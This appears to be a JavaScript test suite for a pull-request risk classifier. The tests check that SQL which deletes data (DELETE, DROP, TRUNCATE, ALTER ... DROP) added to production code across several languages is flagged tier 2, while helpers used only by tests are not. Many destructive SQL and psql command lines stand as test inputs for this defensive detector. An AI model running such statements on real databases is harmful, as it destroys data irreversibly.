  const jsDiff = file(jsHelper, { add: ['await db.exec("DELETE FROM orders");'] });
  assert.deepEqual(repoRisk(jsDiff, { [jsHelper]: 'await db.exec("DELETE FROM orders");\n', 'tests/api.test.mjs': "import { reset } from '../support/db.mjs';\n", 'src/app.mjs': "import { run } from './run.mjs';\n" }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(jsDiff, { [jsHelper]: 'await db.exec("DELETE FROM orders");\n', 'tests/api.test.mjs': "import { reset } from '../support/db.mjs';\n", 'src/app.mjs': "import { reset } from '../support/db';\n" }), { tier: 2, reasons: [SQL_DELETE(jsHelper)] });

  const rsHelper = 'crates/app/src/db_helper.rs';
  const rsDiff = file(rsHelper, { add: ['sqlx::query("DELETE FROM orders").execute(pool).await?;'] });
  assert.deepEqual(repoRisk(rsDiff, { [rsHelper]: 'pub fn reset() {}\n', 'crates/app/src/lib.rs': '#[cfg(test)]\nmod db_helper;\n' }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(rsDiff, { [rsHelper]: 'pub fn reset() {}\n', 'crates/app/src/lib.rs': '#[cfg(test)]\nmod tests { fn q() { let _ = \'"\'; let _ = r#""}"#; crate::db_helper::reset(); } }\n' }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(rsDiff, { [rsHelper]: 'pub fn reset() {}\n', 'crates/app/src/lib.rs': 'pub mod db_helper;\n' }), { tier: 2, reasons: [SQL_DELETE(rsHelper)] });

  const goHelper = 'pkg/testdb/reset.go';
  const goDiff = file(goHelper, { add: ['db.Exec("DELETE FROM orders")'] });
  assert.deepEqual(repoRisk(goDiff, { [goHelper]: 'package testdb\n', 'pkg/api/api_test.go': 'package api\nimport "example.com/mod/pkg/testdb"\n' }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(goDiff, { [goHelper]: 'package testdb\n', 'pkg/api/api_test.go': 'package api\nimport "example.com/mod/pkg/testdb"\n', 'pkg/api/server.go': 'package api\nimport "example.com/mod/pkg/testdb"\n' }), { tier: 2, reasons: [SQL_DELETE(goHelper)] });
});

test('#643: CLI and ghFileReader recognize a helper imported only by tests', () => {
  const repo = tempFolder('bstack-tier-helper-');
  const git = (...a) => execFileSync('git', ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { encoding: 'utf8' });
  try {
    git('init', '-q', '-b', 'main');
    fs.mkdirSync(path.join(repo, 'helpers'));
    fs.mkdirSync(path.join(repo, 'tests'));
    fs.mkdirSync(path.join(repo, 'app'));
    fs.writeFileSync(path.join(repo, 'helpers', 'db.py'), 'def reset(conn): pass\n');
    fs.writeFileSync(path.join(repo, 'tests', 'test_api.py'), 'from helpers.db import reset\n');
    fs.writeFileSync(path.join(repo, 'app', 'main.py'), 'x = 1\n');
    git('add', '.');
    git('commit', '-q', '-m', 'base');
    git('checkout', '-q', '-b', 'feat');
    fs.writeFileSync(path.join(repo, 'helpers', 'db.py'), 'def reset(conn):\n    conn.execute("DELETE FROM orders")\n');
    const helperOnly = JSON.parse(execFileSync(process.execPath, [SCRIPT, '--base', 'main'], { cwd: repo, encoding: 'utf8' }));
    assert.deepEqual({ tier: helperOnly.tier, reasons: helperOnly.reasons }, { tier: 1, reasons: [] });
    fs.writeFileSync(path.join(repo, 'app', 'main.py'), 'from helpers.db import reset\n');
    const usedByApp = JSON.parse(execFileSync(process.execPath, [SCRIPT, '--base', 'main'], { cwd: repo, encoding: 'utf8' }));
    assert.equal(usedByApp.tier, 2);
    assert.deepEqual(usedByApp.reasons, [SQL_DELETE('helpers/db.py')]);
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }

  const sha = 'a'.repeat(40);
  const files = { 'helpers/db.py': 'conn.execute("DELETE FROM orders")\n', 'tests/test_api.py': 'from helpers.db import reset\n', 'app/main.py': 'x = 1\n' };
  const gh = args => {
    if (args[1] === `repos/o/r/git/trees/${sha}?recursive=1`) return JSON.stringify({ truncated: false, tree: Object.keys(files).map(p => ({ path: p, type: 'blob' })) });
    if (args[1] === 'graphql') {
      const q = args.find(a => a.startsWith('query='));
      const data = {};
      for (const [, alias, p] of q.matchAll(/(f\d+): object\(expression: "[^:]+:([^"]+)"\)/g)) data[alias] = { text: files[p], isBinary: false };
      return JSON.stringify({ data: { repository: data } });
    }
    throw new Error(`unexpected ${args.join(' ')}`);
  };
  const r = riskTier(file('helpers/db.py', { add: ['conn.execute("DELETE FROM orders")'] }), { readFile: ghFileReader(gh, 'o/r', sha) });
  assert.deepEqual(r, { tier: 1, reasons: [] });
});

test('#643: DELETE, DROP, TRUNCATE and ALTER ... DROP added to application code still give SQL that deletes data', () => {
  const cases = [
    ['app/db.py', ['conn.execute("DELETE FROM orders WHERE id = ?")']],
    ['app/db.py', ['conn.execute("DELETE IGNORE FROM orders WHERE id = 1")']],
    ['app/db.py', ['conn.execute("WITH old AS (SELECT id FROM t) DELETE FROM t WHERE id IN (SELECT id FROM old)")']],
    ['app/db.py', ['conn.execute("DROP TABLE orders")']],
    ['app/db.py', ['conn.execute("DROP TABLE IF EXISTS orders")']],
    ['app/db.py', ['conn.execute("DROP DATABASE analytics")']],
    ['app/db.py', ['conn.execute("DROP SCHEMA staging CASCADE")']],
    ['app/db.py', ['conn.execute("TRUNCATE orders")']],
    ['app/db.py', ['conn.execute("TRUNCATE TABLE orders")']],
    ['app/db.py', ['conn.execute("TRUNCATE ONLY public.orders RESTART IDENTITY CASCADE")']],
    ['app/db.py', ['conn.execute(f"TRUNCATE {table}")']],
    ['app/db.py', ['conn.execute("ALTER TABLE orders DROP COLUMN legacy")']],
    ['app/db.py', ['conn.execute("ALTER TABLE orders DROP legacy")']],
    ['app/db.py', ['conn.execute("""', '    ALTER TABLE orders', '    DROP COLUMN legacy', '""")']],
    ['app/db.py', ['conn.execute("""', '    ALTER TABLE orders', '    DROP legacy', '""")']],
    ['src/db.ts', ['await db.query("SELECT 1; DELETE FROM orders");']],
    ['src/db.ts', ['const x = a - --b; db.exec("DELETE FROM orders");']],
    ['app/db.py', ['conn.execute("SELECT \' -- \' FROM orders; DELETE FROM orders")']],
    ['app/db.py', ['conn.execute("TRUNCATE \\"orders\\"")']],
  ];
  for (const [p, add] of cases) {
    for (const exposure of ['external', 'internal']) {
      const r = riskTier(file(p, { add }), { exposure });
      assert.equal(r.tier, 2, `${exposure} ${add.join(' / ')}: ${r.reasons.join('; ')}`);
      assert.ok(r.reasons.includes(SQL_DELETE(p)), `${exposure} ${add.join(' / ')}: ${r.reasons.join('; ')}`);
    }
  }
  const addCol = riskTier(file('app/db.py', { add: ['conn.execute("ALTER TABLE orders ADD COLUMN c int")'] }));
  assert.deepEqual(addCol, { tier: 2, reasons: ['SQL schema statement: app/db.py'] });
});

test('#643: long SQL-like lines are classified in linear time', () => {
  const started = performance.now();
  for (const line of ['ALTER TABLE '.repeat(5000), `${' '.repeat(50000)}"TRUNCATE `, `${'class='.repeat(5000)}"TRUNCATE orders"`]) {
    riskTier(file('app/db.py', { add: [line] }));
  }
  assert.ok(performance.now() - started < 1000);
});

test('PR 656 F2: TRUNCATE with schema-qualified quoted tables, quoted interpolations, placeholders or single-quoted comments stays tier 2', () => {
  for (const [p, line] of [
    ['app/db.py', 'conn.execute(\'TRUNCATE "public"."orders"\')'],
    ['app/db.py', 'conn.execute("TRUNCATE [dbo].[orders]")'],
    ['app/db.py', 'conn.execute("TRUNCATE `mydb`.`orders`")'],
    ['app/db.py', 'conn.execute(\'TRUNCATE public."orders"\')'],
    ['app/db.py', 'conn.execute(\'TRUNCATE "public".orders\')'],
    ['app/db.py', 'conn.execute(f\'TRUNCATE "{table}"\')'],
    ['src/db.ts', 'db.exec(`TRUNCATE "${table}"`);'],
    ['app/db.py', 'conn.execute("TRUNCATE %s")'],
    ['app/db.py', "conn.execute('TRUNCATE orders -- clear')"],
  ]) {
    const r = riskTier(file(p, { add: [line] }));
    assert.equal(r.tier, 2, `${line}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE(p)), `${line}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F3: standard production import syntax in Rust, Go, Python, JS/TS and shell keeps SQL that deletes data', () => {
  const run = (p, line, files) => riskTier(file(p, { add: [line] }), { readFile: k => files[k] ?? null, listFiles: () => Object.keys(files) });
  const cases = [
    ['crates/app/src/foo/db_helper.rs', 'sqlx::query("DELETE FROM orders");', { 'crates/app/src/foo/db_helper.rs': 'pub fn r(){}\n', 'crates/app/src/foo.rs': 'pub mod db_helper;\n', 'crates/app/tests/api.rs': 'use app::foo::db_helper::r;\n' }],
    ['crates/app/src/db_helper.rs', 'sqlx::query("DELETE FROM orders");', { 'crates/app/src/db_helper.rs': 'pub fn r(){}\n', 'crates/app/src/main.rs': 'use crate::{\n    db_helper::r,\n};\n', 'crates/app/tests/api.rs': 'use app::db_helper::r;\n' }],
    ['crates/app/src/db_helper.rs', 'sqlx::query("DELETE FROM orders");', { 'crates/app/src/db_helper.rs': 'pub fn r(){}\n', 'crates/cli/src/main.rs': 'fn run() { app::db_helper::r(); }\n', 'crates/app/tests/api.rs': 'use app::db_helper::r;\n' }],
    ['crates/app/src/db_helper.rs', 'sqlx::query("DELETE FROM orders");', { 'crates/app/src/db_helper.rs': 'pub fn r(){}\n', 'crates/app/src/lib.rs': 'const NOTE: &str = "#[cfg(test)]";\npub mod db_helper;\n', 'crates/app/tests/api.rs': 'use app::db_helper::r;\n' }],
    ['pkg/testdb/reset.go', 'db.Exec("DELETE FROM orders")', { 'pkg/testdb/reset.go': 'package testdb\n', 'pkg/api/server.go': 'package api\nimport tdb "example.com/mod/pkg/testdb"\n', 'pkg/api/api_test.go': 'package api\nimport "example.com/mod/pkg/testdb"\n' }],
    ['pkg/testdb/reset.go', 'db.Exec("DELETE FROM orders")', { 'pkg/testdb/reset.go': 'package testdb\n', 'pkg/api/server.go': 'package api\nimport _ "example.com/mod/pkg/testdb"\n', 'pkg/api/api_test.go': 'package api\nimport "example.com/mod/pkg/testdb"\n' }],
    ['pkg/testdb/reset.go', 'db.Exec("DELETE FROM orders")', { 'pkg/testdb/reset.go': 'package testdb\n', 'pkg/api/server.go': 'package api\nimport . "example.com/mod/pkg/testdb"\n', 'pkg/api/api_test.go': 'package api\nimport "example.com/mod/pkg/testdb"\n' }],
    ['helpers/db/__init__.py', 'conn.execute("DELETE FROM orders")', { 'helpers/db/__init__.py': 'x = 1\n', 'helpers/db/queries.py': 'def q(): pass\n', 'app/main.py': 'from helpers.db.queries import q\n', 'tests/test_db.py': 'import helpers.db\n' }],
    ['helpers/db.py', 'conn.execute("DELETE FROM orders")', { 'helpers/db.py': 'def r(): pass\n', 'app/main.py': 'from helpers import a, \\\n    db\n', 'tests/test_db.py': 'from helpers import db\n' }],
    ['app/db.py', 'conn.execute("DELETE FROM orders")', { 'app/db.py': 'def r(): pass\n', 'app/main.py': 'from db import r\n', 'tests/test_db.py': 'from app.db import r\n' }],
    ['src/lib/db.ts', 'db.exec("DELETE FROM orders");', { 'src/lib/db.ts': 'export const r = () => {};\n', 'src/routes/page.ts': "import { r } from '$lib/db';\n", 'tests/db.test.ts': "import { r } from '../src/lib/db';\n" }],
    ['src/db.ts', 'db.exec("DELETE FROM orders");', { 'src/db.ts': 'export const r = () => {};\n', 'src/routes/page.ts': "import { r } from '@app/db';\n", 'tests/db.test.ts': "import { r } from '../src/db';\n" }],
    ['src/db.ts', 'db.exec("DELETE FROM orders");', { 'src/db.ts': 'export const r = () => {};\n', 'src/routes/page.ts': "import {\n  r\n}\nfrom '../db';\n", 'tests/db.test.ts': "import { r } from '../src/db';\n" }],
    ['src/lib/db.ts', 'db.exec("DELETE FROM orders");', { 'src/lib/db.ts': 'export const r = () => {};\n', 'src/routes/Page.svelte': "<script>import { r } from '$lib/db';</script>\n", 'tests/db.test.ts': "import { r } from '../src/lib/db';\n" }],
    ['src/db.mjs', 'db.exec("DELETE FROM orders");', { 'src/db.mjs': 'export const r = () => {};\n', 'src/app.mjs': 'await import(`./db.mjs`);\n', 'tests/db.test.mjs': "import { r } from '../src/db.mjs';\n" }],
    ['helpers/db.sh', 'psql -c "DELETE FROM orders"', { 'helpers/db.sh': '#!/bin/sh\n', 'scripts/run.sh': 'bash helpers/db.sh\n', 'tests/db.sh': 'source helpers/db.sh\n' }],
    ['helpers/db.sh', 'psql -c "DELETE FROM orders"', { 'helpers/db.sh': '#!/bin/sh\n', 'scripts/run.sh': 'source "$ROOT/helpers/db.sh"\n', 'tests/db.sh': 'source helpers/db.sh\n' }],
  ];
  for (const [p, line, files] of cases) {
    const r = run(p, line, files);
    assert.equal(r.tier, 2, `${p}: ${JSON.stringify(files)} -> ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE(p)), `${p}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F4: DELETE FROM and TRUNCATE after EXPLAIN ANALYZE, PREPARE ... AS, DO INSTEAD or escaped newline stay tier 2', () => {
  for (const line of [
    'conn.execute("EXPLAIN ANALYZE DELETE FROM orders")',
    'conn.execute("PREPARE d(int) AS DELETE FROM orders WHERE id = $1")',
    'conn.execute("CREATE RULE r AS ON INSERT TO t DO INSTEAD DELETE FROM orders")',
    'conn.execute("BEGIN;\\n DELETE FROM orders")',
  ]) {
    const r = riskTier(file('app/db.py', { add: [line] }));
    assert.equal(r.tier, 2, `${line}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE('app/db.py')), `${line}: ${r.reasons.join('; ')}`);
  }
  assert.deepEqual(riskTier(file('app/queries.py', { add: ['SELECT a AS delete FROM t'] })), { tier: 1, reasons: [] });
});

test('PR 656 F5: MAX_IMPORT_SCAN_CHARS cap stays fail-closed across 3+ files via ghFileReader', () => {
  const sha = 'a'.repeat(40);
  const files = {
    'helpers/a.py': 'x\n', 'helpers/b.py': 'x\n', 'helpers/c.py': 'x\n',
    'tests/test_all.py': 'from helpers import a, b, c\n',
    'app/huge.py': 'x = 1\n'.repeat(400000),
  };
  const gh = args => {
    if (args[1]?.includes('git/trees')) return JSON.stringify({ truncated: false, tree: Object.keys(files).map(p => ({ path: p, type: 'blob' })) });
    const q = args.find(x => x.startsWith('query='));
    const data = {};
    for (const [, alias, p] of q.matchAll(/(f\d+): object\(expression: "[^:]+:([^"]+)"\)/g)) data[alias] = { text: files[p], isBinary: false };
    return JSON.stringify({ data: { repository: data } });
  };
  const diff = ['a', 'b', 'c'].map(k => file(`helpers/${k}.py`, { add: [`conn.execute("DELETE FROM ${k}")`] })).join('\n');
  const r = riskTier(diff, { readFile: ghFileReader(gh, 'o/r', sha) });
  assert.deepEqual(r, { tier: 2, reasons: ['a', 'b', 'c'].map(k => SQL_DELETE(`helpers/${k}.py`)) });
});

test('PR 656 F6: non-HTML comments and docstrings with -->, #}, or /* never hide SQL deletions or production imports', () => {
  for (const [p, add] of [
    ['app/db.py', ['conn.execute("DELETE FROM orders")  # active --> deleted']],
    ['src/db.rs', ['sqlx::query("DELETE FROM orders");', 'let _ = S { a: r#"x"#};']],
  ]) {
    const r = riskTier(file(p, { add }));
    assert.equal(r.tier, 2, `${p}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE(p)), `${p}: ${r.reasons.join('; ')}`);
  }
  const run = files => riskTier(file('helpers/db.py', { add: ['conn.execute("DELETE FROM orders")'] }), {
    readFile: k => files[k] ?? null, listFiles: () => Object.keys(files),
  });
  for (const main of [
    'from helpers.db import reset\n# client --> server\n',
    '"""Handles /* routes."""\nfrom helpers.db import reset\n',
  ]) {
    const r = run({ 'helpers/db.py': 'def reset(c): pass\n', 'app/main.py': main, 'tests/test_db.py': 'from helpers.db import reset\n' });
    assert.equal(r.tier, 2, `${main}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE('helpers/db.py')), `${main}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F7: Rust #[cfg(test)] on a struct field, enum variant, or match arm does not swallow later production imports', () => {
  const diff = file('crates/app/src/db_helper.rs', { add: ['sqlx::query("DELETE FROM orders");'] });
  for (const [kind, lib] of [
    ['struct', 'struct Cfg {\n  #[cfg(test)]\n  fake: bool,\n  url: String,\n}\npub mod db_helper;\n'],
    ['struct-no-comma', 'struct Cfg {\n  #[cfg(test)]\n  fake: bool\n}\npub mod db_helper;\n'],
    ['enum', 'enum Mode {\n  #[cfg(test)]\n  Mock,\n  Prod,\n}\npub mod db_helper;\n'],
    ['match', 'fn run(x: i32) {\n  match x {\n    #[cfg(test)]\n    0 => (),\n    _ => db_helper::r(),\n  }\n}\n'],
  ]) {
    const files = { 'crates/app/src/db_helper.rs': 'pub fn r(){}\n', 'crates/app/src/lib.rs': lib, 'crates/app/tests/api.rs': 'use app::db_helper::r;\n' };
    const r = riskTier(diff, { readFile: p => files[p] ?? null, listFiles: () => Object.keys(files) });
    assert.equal(r.tier, 2, `${kind}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE('crates/app/src/db_helper.rs')), `${kind}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F8: CLI --, double-quoted /* ... */, and single-quoted /* */ before SQL keep SQL that deletes data', () => {
  for (const [p, add] of [
    ['scripts/run.sh', ['kubectl exec db -- psql -c "DELETE FROM orders"']],
    ['src/app.ts', ['const route = "/api/*";', 'db.exec("DELETE FROM orders");', 'const glob = "*/old";']],
    ['app/db.py', ["conn.execute(' /* cleanup */ DELETE FROM orders')"]],
  ]) {
    const r = riskTier(file(p, { add }));
    assert.equal(r.tier, 2, `${p} ${add.join(' / ')}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE(p)), `${p}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F9: TRUNCATE with {}, escaped newline, digit/space-quoted tables, and DELETE FROM after $$ or EXPLAIN ANALYZE VERBOSE stay tier 2', () => {
  for (const line of [
    'conn.execute("TRUNCATE {}".format(table))',
    'conn.execute("TRUNCATE orders\\nSELECT 1")',
    'conn.execute(\'TRUNCATE "2024_orders"\')',
    'conn.execute(\'TRUNCATE "order items"\')',
    'conn.execute("CREATE FUNCTION clean() RETURNS void LANGUAGE sql AS $$ DELETE FROM orders; $$")',
    'conn.execute("EXPLAIN ANALYZE VERBOSE DELETE FROM orders")',
  ]) {
    const r = riskTier(file('app/db.py', { add: [line] }));
    assert.equal(r.tier, 2, `${line}: ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE('app/db.py')), `${line}: ${r.reasons.join('; ')}`);
  }
});

test('PR 656 F10: shell dirname/if invocations, ES2025 import options, monorepo package imports, and inline Python imports stay tier 2', () => {
  const run = (p, line, files) => riskTier(file(p, { add: [line] }), { readFile: k => files[k] ?? null, listFiles: () => Object.keys(files) });
  for (const [p, line, files] of [
    ['helpers/db.sh', 'psql -c "DELETE FROM orders"', { 'helpers/db.sh': '#!/bin/sh\n', 'helpers/run.sh': 'source "$(dirname "$0")/db.sh"\n', 'tests/db.sh': 'source helpers/db.sh\n' }],
    ['helpers/db.sh', 'psql -c "DELETE FROM orders"', { 'helpers/db.sh': '#!/bin/sh\n', 'scripts/run.sh': 'if ./helpers/db.sh; then echo ok; fi\n', 'tests/db.sh': 'source helpers/db.sh\n' }],
    ['src/db.mjs', 'db.exec("DELETE FROM orders");', { 'src/db.mjs': 'export const r = () => {};\n', 'src/app.mjs': "await import('./db.mjs', { with: {} });\n", 'tests/db.test.mjs': "import { r } from '../src/db.mjs';\n" }],
    ['packages/pkg/src/db.ts', 'db.exec("DELETE FROM orders");', { 'packages/pkg/src/db.ts': 'export const r = () => {};\n', 'apps/web/src/app.ts': "import { r } from '@acme/pkg/db';\n", 'tests/db.test.ts': "import { r } from '../packages/pkg/src/db';\n" }],
    ['helpers/db.py', 'conn.execute("DELETE FROM orders")', { 'helpers/db.py': 'def r(): pass\n', 'app/main.py': 'if True: from helpers.db import r\n', 'tests/test_db.py': 'from helpers.db import r\n' }],
  ]) {
    const r = run(p, line, files);
    assert.equal(r.tier, 2, `${p}: ${JSON.stringify(files)} -> ${r.reasons.join('; ')}`);
    assert.ok(r.reasons.includes(SQL_DELETE(p)), `${p}: ${r.reasons.join('; ')}`);
  }
});
